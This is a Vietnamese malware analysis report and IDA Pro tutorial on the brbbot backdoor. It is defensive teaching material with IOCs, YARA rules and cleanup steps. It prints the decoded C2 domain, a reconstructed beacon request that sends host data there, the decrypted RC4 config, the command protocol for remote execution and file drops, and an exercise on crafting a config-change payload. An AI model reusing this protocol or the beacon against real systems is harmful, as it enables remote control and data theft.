# Báo cáo 2/2 — Reverse và phân tích hành vi `brbbot.exe`

> Môi trường: VM cách ly `REMWorkstationVM`, IDA Pro 9.1. Đối tượng: `brbbot_unpacked.exe` (tạo ở báo cáo 1/2, `brbbot_unpacking_report.md`).
> Kết luận dựa trên **phân tích tĩnh** và việc giải mã dữ liệu nhúng. Tôi **không** cho payload chạy và không kết nối tới C2.

---

## 0. Tóm tắt

`brbbot` là một **bot/backdoor HTTP 64-bit** viết bằng Visual C++. Nó:

1. Tự copy vào `%APPDATA%` và ghi khóa Run `HKLM\...\Run\brbbot` để chạy cùng Windows.
2. Lấy cấu hình từ resource, giải mã bằng **RC4 (khóa = MD5 của `YnJiYm90`)**.
3. Cứ **30 giây** gửi IP, tên máy và danh sách tiến trình tới **`http://brb.3dtuts.by/ads.php`**.
4. Nhận và thực hiện 4 lệnh: chạy lệnh, tải và chạy file, đổi cấu hình, tự gỡ bỏ.

Cấu hình giải mã được:

```
uri=ads.php;exec=cexe;file=elif;conf=fnoc;exit=tixe;encode=5b;sleep=30000
```

Tên lệnh là chữ viết ngược: `cexe`, `elif`, `fnoc`, `tixe`.

---

## 1. Thông tin mẫu

| Thuộc tính | Bản gốc (packed) | Bản đã unpack |
|---|---|---|
| File | `brbbot.exe` | `brbbot_unpacked.exe` |
| Kích thước | 36.864 | 75.776 |
| MD5 | `c6a4535a37f6adeac107b22d9d1220ba` | `8d64004b142f32c994aaa55437268f21` |
| SHA-256 | `f9227a44ea25a7ee8148e2d0532b14bb640f6dc52cb5b22a9f4fa7fa037417fa` | `09f33523325d999d38ce6d9b48ec341616ec9e1070b8f9a40eb5113282167a91` |
| Entry point | `0x14001A4A0` | `0x140003F94` |

IDA nhận ra 208 hàm, trong đó 177 là hàm thư viện. Mã của tác giả chỉ gồm **16 hàm**, từ `0x140001000` tới `0x140003570`.

### 1.1. Manh mối từ chuỗi và import

| Dấu hiệu | Địa chỉ | Ý nghĩa |
|---|---|---|
| `CONFIG` | `0x14000FDF8` | Loại resource chứa cấu hình |
| `brbconfig.tmp` | `0x14000FE00` | File cấu hình trên đĩa |
| `YnJiYm90` | `0x14000FE10` | Nguồn sinh khóa RC4 (Base64 của `brbbot`) |
| `exec`, `file`, `conf`, `exit`, `sleep`, `encode` | `0x14000FE20`+ | Tên trường cấu hình |
| `...\CurrentVersion\Run`, `brbbot` | `0x14000FE80`, `0x14000FEB0` | Persistence |
| `Mozilla/4.0 (compatible; MSIE 8.0; ...)` | `0x14000FF30` | User-Agent giả |
| `ZwQuerySystemInformation` | `0x14000FF98` | Liệt kê tiến trình |
| `Crypt*`, `Internet*`, `Http*`, `Reg*` | IAT | Mã hóa, C2, registry |

Không có chuỗi tên miền C2 ở dạng rõ, vì nó bị XOR (mục 4.3).

---

## 2. Bản đồ hàm

| Hàm | Tên gợi ý | Vai trò |
|---|---|---|
| `0x1400027C0` | `wWinMain` | Khung điều khiển |
| `0x140002230` | `install_persistence` | Copy vào `%APPDATA%` + Run key |
| `0x140001150` | `drop_config_resource` | Resource `CONFIG`/101 → `brbconfig.tmp` |
| `0x1400012E0` | `load_config` | Giải mã và tách 7 trường |
| `0x140002C50` | `read_decrypt_config` | Đọc file + RC4 |
| `0x140002940` | `encrypt_write_config` | RC4 + ghi file |
| `0x140001000` | `cfg_get_value` | Lấy giá trị `key=...;` |
| `0x140001C10` | `beacon` | Tạo URL và gọi C2 |
| `0x140003300` | `get_process_list` | Danh sách tiến trình |
| `0x140001770` | `get_local_ip` | IP nội bộ |
| `0x140002F50` | `http_connect` | WinINet, cổng 80 |
| `0x140003030` | `http_get` | Gửi GET, chỉ nhận mã 200 |
| `0x140001840` | `parse_c2_response` | Tách lệnh từ phản hồi |
| `0x140001FB0` | `dispatch_command` | Thực hiện lệnh |
| `0x140003100` | `drop_and_execute` | Ghi file tạm rồi chạy |
| `0x140002550` | `uninstall` | Gỡ dấu vết |

### 2.1. Biến toàn cục

| Địa chỉ | Tên | Kiểu |
|---|---|---|
| `0x140014560` | `g_Config` | `BRB_CONFIG` (`0x51C` byte) |
| `0x140014540` | `g_Cmd` | `BRB_CMD` (`0x18` byte) |
| `0x140014558` | `g_hExitEvent` | `HANDLE`, báo hiệu thoát |

```c
struct BRB_CONFIG {        // offset
    char uri[260];         // 0x000  "ads.php"
    char cmd_exec[260];    // 0x104  "cexe"
    char cmd_exit[260];    // 0x208  "tixe"
    char cmd_conf[260];    // 0x30C  "fnoc"
    char cmd_file[260];    // 0x410  "elif"
    int  xor_key;          // 0x514  0x5B
    int  sleep_ms;         // 0x518  30000
};

struct BRB_CMD {
    int   type;            // 0x00  1=exec 2=exit 3=conf 4=file
    int   pad;
    char *data;            // 0x08  tham số
    int   len;             // 0x10
};
```

---

## 3. Luồng chính

```
wWinMain
 ├─ WSAStartup
 ├─ install_persistence()              ← bỏ qua lỗi, vẫn chạy tiếp
 ├─ drop_config_resource()             ── lỗi ─┐
 ├─ load_config(&g_Config)             ── lỗi ─┤
 ├─ g_hExitEvent = CreateEventW()              │
 ├─ do {                                       │
 │     beacon()                                │
 │     parse_c2_response()                     │
 │     dispatch_command()                      │
 │  } while (WaitForSingleObject(              │
 │         g_hExitEvent, sleep_ms) != 0)       │
 └─ uninstall()  ◄─────────────────────────────┘
```

- `WaitForSingleObject` vừa làm **bộ hẹn giờ** vừa kiểm tra lệnh thoát. Hết giờ trả `0x102` nên lặp tiếp; event được đặt trả `0` nên thoát.
- Nếu không giải mã được cấu hình, bot **tự gỡ bỏ** thay vì chạy tiếp.

---

## 4. Phân tích chi tiết

### 4.1. Persistence — `install_persistence`

```c
GetModuleFileNameA(self);
GetEnvironmentVariableA("APPDATA", dir);
inAppData = strstr(self, dir) != 0;
dest = dir + strrchr(self, '\\');                  // %APPDATA%\<tên file hiện tại>
if (CopyFileA(self, dest, FALSE) || inAppData) {
    RegOpenKeyExA(HKLM, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_WRITE);
    RegSetValueExA("brbbot", REG_SZ, dest);
    if (!inAppData) MoveFileExA(self, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
    MoveFileExA("brbconfig.tmp", NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
}
```

- **Tên file đích giữ nguyên tên lúc chạy**, không cố định là `brbbot.exe`. Tên value registry luôn là `brbbot`.
- Ghi HKLM **cần quyền admin**. Thiếu quyền thì bản copy bị xóa và không có persistence, nhưng bot vẫn chạy trong phiên đó.
- Xóa file gốc được hoãn tới lần khởi động sau.

### 4.2. Cấu hình — resource + RC4

`drop_config_resource` lấy resource loại `CONFIG`, ID `101` (RVA `0x17070`, **73 byte**) và ghi nguyên trạng ra `brbconfig.tmp` trong thư mục làm việc hiện tại.

`read_decrypt_config` giải mã:

```c
CryptAcquireContextW("Microsoft Enhanced Cryptographic Provider v1.0", PROV_RSA_FULL);
CryptCreateHash(CALG_MD5 /*0x8003*/);
CryptHashData("YnJiYm90", 8);
CryptDeriveKey(CALG_RC4 /*0x6801*/, hash, 0x800000 /* 128 bit */);
CryptDecrypt(...);
```

| Thành phần | Giá trị |
|---|---|
| Khóa RC4 | `MD5("YnJiYm90")` = `e2834a5bba1c28b7f536bd3ec5f1d8e0` |
| Dữ liệu mã hóa | `b89cc3aadf98671166abfe2379076e17f3b7447cdd2afa3079564c75a276717d72913a1ada028e81e3273cc2367cc048a017eddc01442d952c1d123c88bfce2d6bc0611646b50c1692` |
| Bản rõ | `uri=ads.php;exec=cexe;file=elif;conf=fnoc;exit=tixe;encode=5b;sleep=30000` |

Đã kiểm chứng hai cách: RC4 tự viết và chính bộ CryptoAPI của Windows. Kết quả trùng nhau.

> Chuỗi `YnJiYm90` được băm **nguyên văn**. Chương trình không giải Base64 nó.

### 4.3. Tên miền C2

14 byte tại `0x1400133E8` là `#3#or%5452o#8A`, được XOR với `0x41` ngay trước khi dùng:

```
"#3#or%5452o#8A" ^ 0x41  =  "brb.3dtuts.by\0"
```

Tên miền **gắn cứng trong code**, không nằm trong cấu hình. Vì vậy lệnh `fnoc` đổi được URI, tên lệnh, chu kỳ, nhưng không đổi được máy chủ.

### 4.4. Beacon

Định dạng `%s?i=%s&c=%s&p=%s`:

```
GET /ads.php?i=<IP nội bộ>&c=<tên máy>&p=<hex(XOR(danh sách tiến trình))> HTTP/1.1
Host: brb.3dtuts.by
User-Agent: Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; Trident/4.0)
Connection: close
```

(Dòng `Host` do WinINet thêm; dựng lại từ mã, chưa bắt gói thực tế.)

| Trường | Nguồn |
|---|---|
| `i` | `gethostname` → `gethostbyname` → `inet_ntoa`, địa chỉ đầu tiên |
| `c` | `GetComputerNameA` |
| `p` | `ZwQuerySystemInformation(5)`, ghép dạng `Idle;System;smss.exe;...`, XOR `0x5B`, đổi ra hex |

Ví dụ: `Idle;System;smss.exe` thành `123f373e600822282f3e366028362828753e233e`. Do tiến trình đầu luôn là `Idle;`, tham số `p` luôn bắt đầu bằng **`123f373e60`** khi khóa là `0x5B`. Đây là dấu hiệu mạng rất tốt.

- Cổng `0x50` (80), HTTP không mã hóa.
- Kết nối, gửi và nhận đều có timeout 60 giây.
- Cờ request `0x8404F700` gồm RELOAD, NO_CACHE_WRITE, NO_AUTH, PRAGMA_NOCACHE và các cờ bỏ qua lỗi chứng chỉ.
- Chỉ xử lý phản hồi có mã **200**.

### 4.5. Lệnh từ C2

`parse_c2_response` cắt nội dung ở `\r`, `\n` hoặc tab đầu tiên. Phần trước dấu cách là tên lệnh, phần sau là tham số.

| Phản hồi | `type` | Hành vi |
|---|---|---|
| `cexe <lệnh>` | 1 | `CreateProcessA(NULL, <lệnh>)` |
| `tixe` | 2 | `SetEvent`, thoát vòng lặp, `uninstall()` |
| `fnoc <hex>` | 3 | Đổi hex ra byte, mã hóa RC4, ghi `brbconfig.tmp`, nạp lại cấu hình |
| `elif <hex>` | 4 | Đổi hex ra byte, ghi `%TEMP%\brb*.tmp`, chạy bằng `CreateProcessA` |

Các điểm dễ bỏ sót:

- **`cexe` không tự gọi `cmd.exe`**. Muốn dùng `dir` hay dấu `>`, C2 phải gửi `cexe cmd.exe /c ...`. Bot cũng không gửi output về.
- **Cấu hình mới không sống qua lần khởi động lại**: `drop_config_resource` luôn ghi đè `brbconfig.tmp` bằng resource gốc trước khi đọc.
- File `elif` tải về được đánh dấu xóa ở lần khởi động sau.
- So khớp lệnh theo độ dài ngắn hơn, nên `cex` cũng được coi là `cexe`.

### 4.6. Gỡ bỏ — `uninstall`

1. Đánh dấu file đang chạy để xóa khi khởi động lại.
2. Xóa `brbconfig.tmp`.
3. Xóa `<SysWOW64>\<tên file>`.
4. Xóa value `brbbot` trong khóa Run.

Bước 3 có vẻ là **lỗi hoặc tàn dư** của phiên bản cũ: bot cài vào `%APPDATA%` chứ không phải SysWOW64. Bản trong `%APPDATA%` chỉ được dọn khi chính nó là file đang chạy.

### 4.7. Những gì không thấy

Trong 16 hàm của tác giả, tôi không thấy anti-debug, anti-VM, tiêm tiến trình, keylogger hay cơ chế tự lây lan. `IsDebuggerPresent` có trong import nhưng thuộc thư viện C. Khả năng gây hại chính nằm ở hai lệnh `cexe` và `elif`.

---

## 5. Vòng đời hành vi

> ✅ = xác minh từ mã hoặc giải mã trực tiếp. ⚠️ = cần xác minh động.

1. ✅ Stub UPX giải nén payload.
2. ✅ Copy vào `%APPDATA%`, ghi Run key (cần admin).
3. ✅ Tạo `brbconfig.tmp`, giải mã cấu hình.
4. ✅ Mỗi 30 giây gửi thông tin máy tới `brb.3dtuts.by/ads.php`.
5. ✅ Thực hiện lệnh nhận được.
6. ✅ Khi nhận `tixe`, xóa dấu vết và thoát.
7. ⚠️ Lệnh và file thực tế do C2 gửi: không biết được từ mẫu.

### 5.1. MITRE ATT&CK

| Kỹ thuật | ID | Bằng chứng |
|---|---|---|
| Software Packing | T1027.002 | UPX sửa header |
| Deobfuscate/Decode | T1140 | RC4 cấu hình, XOR tên miền |
| Registry Run Keys | T1547.001 | `HKLM\...\Run\brbbot` |
| Process Discovery | T1057 | `get_process_list` |
| System Information Discovery | T1082 | `GetComputerNameA` |
| System Network Configuration Discovery | T1016 | `get_local_ip` |
| Web Protocols | T1071.001 | HTTP GET cổng 80 |
| Ingress Tool Transfer | T1105 | Lệnh `elif` |
| Native API | T1106 | `CreateProcessA`, `ZwQuerySystemInformation` |
| File Deletion | T1070.004 | `uninstall` |

---

## 6. IOC và phát hiện

**Host**

- Registry: `HKLM\Software\Microsoft\Windows\CurrentVersion\Run`, value `brbbot`
- File: `%APPDATA%\<tên file gốc>`, `brbconfig.tmp` (73 byte), `%TEMP%\brb*.tmp`

**Mạng**

- Tên miền: `brb[.]3dtuts[.]by`, cổng 80
- URI: `/ads.php?i=...&c=...&p=123f373e60...`
- Chu kỳ khoảng 30 giây

**YARA** (kiểm tra thủ công các chuỗi có trong mẫu; chưa chạy bằng engine YARA vì VM không cài)

```yara
rule brbbot_packed {
    strings:
        $s1 = { 4E 50 58 30 00 00 00 00 }   // "NPX0"
        $s2 = "UPX1"
        $s3 = "UPX!"
    condition:
        uint16(0) == 0x5A4D and $s1 in (0..0x400) and $s2 in (0..0x400) and $s3 in (0..0x400)
}

rule brbbot_payload {
    strings:
        $a = "brbconfig.tmp" ascii
        $b = "YnJiYm90" ascii
        $c = "#3#or%5452o#8A" ascii          // C2 ^ 0x41
        $d = "brbbot" ascii
    condition:
        3 of them
}
```

`brbbot_packed` chỉ nhận ra kiểu sửa header, có thể khớp file UPX khác bị sửa tương tự.

---

## 7. HƯỚNG DẪN REVERSE THỦ CÔNG TRÊN IDA

> Làm trên `C:\Users\REM\Desktop\brbbot_unpack\brbbot_unpacked.exe`.
> Đáp án đã đổi tên và gán struct: `brbbot_unpacked_ANSWER.i64`. **Chỉ mở sau khi tự làm.**

### Phím cần dùng

| Phím | Việc | Phím | Việc |
|---|---|---|---|
| `F5` | Decompile | `N` | Đổi tên |
| `X` | Xem nơi tham chiếu | `Y` | Đổi kiểu dữ liệu |
| `G` | Nhảy tới địa chỉ | `/` | Comment trong pseudocode |
| `Shift+F12` | Strings | `Shift+F1` | Local Types |
| `Esc` | Quay lại | `M` | Đổi số thành hằng có tên |

Cửa sổ Imports: *View → Open subviews → Imports*.

### 7.1. Khảo sát (10 phút)

1. Mở file trong IDA, chọn **Load resources** để thấy `.rsrc`. Đợi phân tích xong.
2. `Shift+F12`: ghi lại các chuỗi ở mục 1.1.
3. Mở Imports, nhóm lại: `Crypt*`, `Internet*/Http*`, `Reg*`, `CreateProcessA`.
4. Viết giả thuyết trước khi đọc code.

✅ **Giả thuyết hợp lý:** bot HTTP, có cấu hình mã hóa, có Run key, chạy được file.

### 7.2. Từ entry point tới `wWinMain`

1. `G` → `140003F94`. Đây là khởi tạo của CRT, không cần đọc sâu.
2. Vào `__tmainCRTStartup`, tìm lời gọi `wWinMain`. IDA thường đã đặt tên sẵn.
3. `F5` tại `1400027C0`.

✅ **Phải thấy:** một vòng `do...while` với điều kiện `WaitForSingleObject(hHandle, dwMilliseconds)`.

**Tự hỏi:** hàm nào chạy trước vòng lặp, trong vòng lặp, sau vòng lặp? Đó là khung cài đặt → beacon → gỡ bỏ.

### 7.3. Persistence

1. Trong Strings, chọn `Software\Microsoft\Windows\CurrentVersion\Run`, bấm `X`. Có **2 nơi** dùng.
2. Nơi có `RegSetValueExA`: `sub_140002230` → `N` → `install_persistence`.
3. Nơi có `RegDeleteValueA`: `sub_140002550` → `N` → `uninstall`.
4. Tại `MoveFileExA(..., 0, 4u)`: chọn số `4`, bấm `M`, chọn `MOVEFILE_DELAY_UNTIL_REBOOT`.
5. Tra `0x20006` = `KEY_WRITE`.

✅ **Kiểm tra:** giải thích được vì sao chạy không có quyền admin thì persistence thất bại.

### 7.4. Giải mã cấu hình

1. `X` vào `YnJiYm90` → tới `sub_140002C50` và `sub_140002940`.
2. Hàm gọi `CryptDecrypt` là `read_decrypt_config`; hàm gọi `CryptEncrypt` là `encrypt_write_config`.
3. Tra hằng: `0x8003` = `CALG_MD5`, `0x6801` = `CALG_RC4`. `0x800000 >> 16` = `0x80` = 128 bit.
4. Suy ra: **khóa RC4 = MD5("YnJiYm90")**.
5. `X` vào `CONFIG` → `sub_140001150` → `drop_config_resource`. Tham số `0x65` là ID 101.
6. Lấy dữ liệu: tại RVA `17070` (VA `140017070`), chọn `0x49` byte, `Shift+E` để xuất hex.
7. Giải mã bằng một trong hai cách:
   - **CyberChef** (có sẵn trong VM): *From Hex* → *RC4*, passphrase `e2834a5bba1c28b7f536bd3ec5f1d8e0` chọn kiểu *Hex*.
   - **IDA**: `Alt+F7` → `decrypt_brbbot_config.py`.

✅ **Phải thấy:** `uri=ads.php;exec=cexe;file=elif;...`

### 7.5. Dựng struct cấu hình

1. `F5` tại `sub_1400012E0`. Ở cuối hàm có loạt `strncpy` vào `a1`, `a1+260`, `a1+520`, `a1+780`, `a1+1040`, rồi `a1+1300`, `a1+1304`.
2. Lần ngược từng biến về lời gọi `sub_140001000(..., "exec", ...)` để biết offset nào là trường nào.
3. `Shift+F1` → `Insert`, dán `struct BRB_CONFIG` ở mục 2.1.
4. Tại chữ ký hàm, bấm `Y`, đổi kiểu `a1` thành `BRB_CONFIG *`.
5. `G` → `140014560`, `N` → `g_Config`, `Y` → `BRB_CONFIG g_Config;`.
6. Làm tương tự với `BRB_CMD` tại `140014540`.
7. Quay lại `wWinMain`, bấm `F5`.

✅ **Phải thấy:** `WaitForSingleObject(hHandle, g_Config.sleep_ms)` và `g_Cmd.data`.

> Đây là bước đáng công nhất: sau khi gán struct, các hàm còn lại gần như tự giải thích.

### 7.6. Tên miền C2

1. Imports → `InternetConnectA` → `X` → `sub_140002F50`. Tên miền là tham số thứ nhất.
2. `X` vào hàm này → tới `sub_140001C10`.
3. Tìm chuỗi `#3#or%5452o#8A` và vòng lặp `^= 0x41` chạy 14 lần.
4. Trong ô lệnh Python ở cuối cửa sổ IDA:

```python
bytes(c ^ 0x41 for c in b"#3#or%5452o#8A")
```

✅ **Phải thấy:** `b'brb.3dtuts.by\x00'`

### 7.7. Beacon

1. Vẫn trong `sub_140001C10`, tìm chuỗi `%s?i=%s&c=%s&p=%s`.
2. Lần từng tham số của `sprintf`:
   - `p`: từ `sub_140003300`, qua vòng XOR với `*(a1+1300)`, rồi vòng `%02x`.
   - `i`: từ `sub_140001770`.
   - `c`: từ `GetComputerNameA`.
3. Mở `sub_140003300`: `ZwQuerySystemInformation` với tham số `5` là `SystemProcessInformation`. Trường ở offset `0x40` là con trỏ tên tiến trình.
4. Tự giải mã một giá trị `p`:

```python
bytes(b ^ 0x5B for b in bytes.fromhex("123f373e600822282f3e366028362828753e233e"))
```

✅ **Phải thấy:** `b'Idle;System;smss.exe'`

### 7.8. Bộ lệnh

1. `F5` tại `sub_140001840`. Các `strncmp` so với `cmd_exec`, `cmd_exit`, `cmd_file`, `cmd_conf`, rồi gán `type` 1, 2, 4, 3.
2. `F5` tại `sub_140001FB0`. IDA hiện chuỗi trừ dần `v5 = type - 1; v6 = v5 - 1; ...`. Đây là `switch` do trình biên dịch sinh ra; tự ghi lại từng nhánh.
3. Nhánh type 4 → `sub_140003100`: `GetTempFileNameA("brb")` → `WriteFile` → `CreateProcessA`.
4. Nhánh type 2 → `SetEvent`. `X` vào handle để nối về vòng lặp trong `wWinMain`.

> **Bẫy decompiler 1:** trước khi sửa kiểu, IDA hiện `sub_140002940(v2)` thiếu tham số. Bấm `Tab` xem asm tại `14000219F`: `mov edx, r12d` là độ dài. Sửa bằng `Y`: `int __fastcall encrypt_write_config(char *buf, int len);`
>
> **Bẫy decompiler 2:** `&v7[~v23]` là cách tính `strlen(lệnh) + 1`, tức bỏ qua tên lệnh **và dấu cách**. Xem asm `repne scasb / not rcx` tại `140001A0C`.

### 7.9. Bài tập

| # | Câu hỏi |
|---|---|
| 1 | C2 trả `cexe dir`. Bot có chạy được không? Vì sao? |
| 2 | Sau `fnoc`, khởi động lại máy thì dùng cấu hình nào? |
| 3 | Chặn IP nào thì đủ, hay nên chặn theo tên miền? Có đổi được tên miền bằng `fnoc` không? |
| 4 | Tạo dữ liệu cho lệnh `fnoc` để đổi chu kỳ thành 5 phút |
| 5 | Trong `%02x`, vì sao tên tiến trình có ký tự không phải ASCII có thể gây tràn bộ đệm? |

<details>
<summary><b>Đáp án</b></summary>

1. Thường là không. `dir` là lệnh nội bộ của `cmd.exe`, còn bot gọi thẳng `CreateProcessA`. Phải là `cexe cmd.exe /c dir`.
2. Cấu hình gốc trong resource, vì `drop_config_resource` ghi đè file trước khi đọc.
3. Nên chặn theo tên miền vì IP có thể đổi. Không đổi được bằng `fnoc` do tên miền gắn cứng trong code.
4. Hex của `uri=ads.php;exec=cexe;file=elif;conf=fnoc;exit=tixe;encode=5b;sleep=300000`. Gửi bản **chưa** mã hóa, vì bot tự mã hóa RC4 trước khi ghi.
5. Asm dùng `movsx`. Byte từ `0x80` trở lên bị mở rộng dấu và in thành 8 ký tự (`ffffffxx`), trong khi bộ đệm chỉ cấp 2 ký tự mỗi byte.

</details>

### 7.10. Xác minh động (tùy chọn, tôi chưa thực hiện)

> Snapshot trước, mạng **Host-only**. Trỏ `brb.3dtuts.by` về máy phân tích hoặc dùng FakeNet/INetSim. Không để mẫu ra Internet.

| Breakpoint | Quan sát |
|---|---|
| `CryptDecrypt` (dừng khi trả về) | Cấu hình bản rõ trong bộ đệm |
| `RegSetValueExA` | Value `brbbot` và đường dẫn |
| `InternetConnectA` | RDX = tên miền |
| `HttpOpenRequestA` | R8 = URI đầy đủ |
| `0x14000287A` | Sau khi tách lệnh: xem `g_Cmd` tại `0x140014540` |

Kết hợp ProcMon (lọc theo tên tiến trình) để đối chiếu file và registry, Wireshark để đối chiếu beacon.

---

## 8. Kết luận

1. `brbbot` là backdoor HTTP nhỏ gọn: persistence, beacon 30 giây, 4 lệnh điều khiển.
2. Lớp che giấu yếu: UPX sửa 1 byte, RC4 khóa cố định, XOR 1 byte. Toàn bộ giải được bằng phân tích tĩnh.
3. Dấu hiệu săn tìm tốt nhất: value Run `brbbot`, file `brbconfig.tmp`, và URL chứa `p=123f373e60`.
4. Khi xử lý sự cố, cần tìm thêm những gì được đưa vào qua `cexe` và `elif`, vì mẫu không cho biết C2 đã gửi gì.

### Xử lý máy nhiễm

1. Cô lập máy, thu RAM trước khi tắt (hai file đã hẹn xóa sẽ mất khi khởi động lại).
2. Lấy bằng chứng: Run key, `brbconfig.tmp`, `%TEMP%\brb*.tmp`, log proxy/DNS.
3. Kết thúc tiến trình, xóa value Run và file trong `%APPDATA%`.
4. Chặn tên miền, tìm các máy khác có cùng beacon.
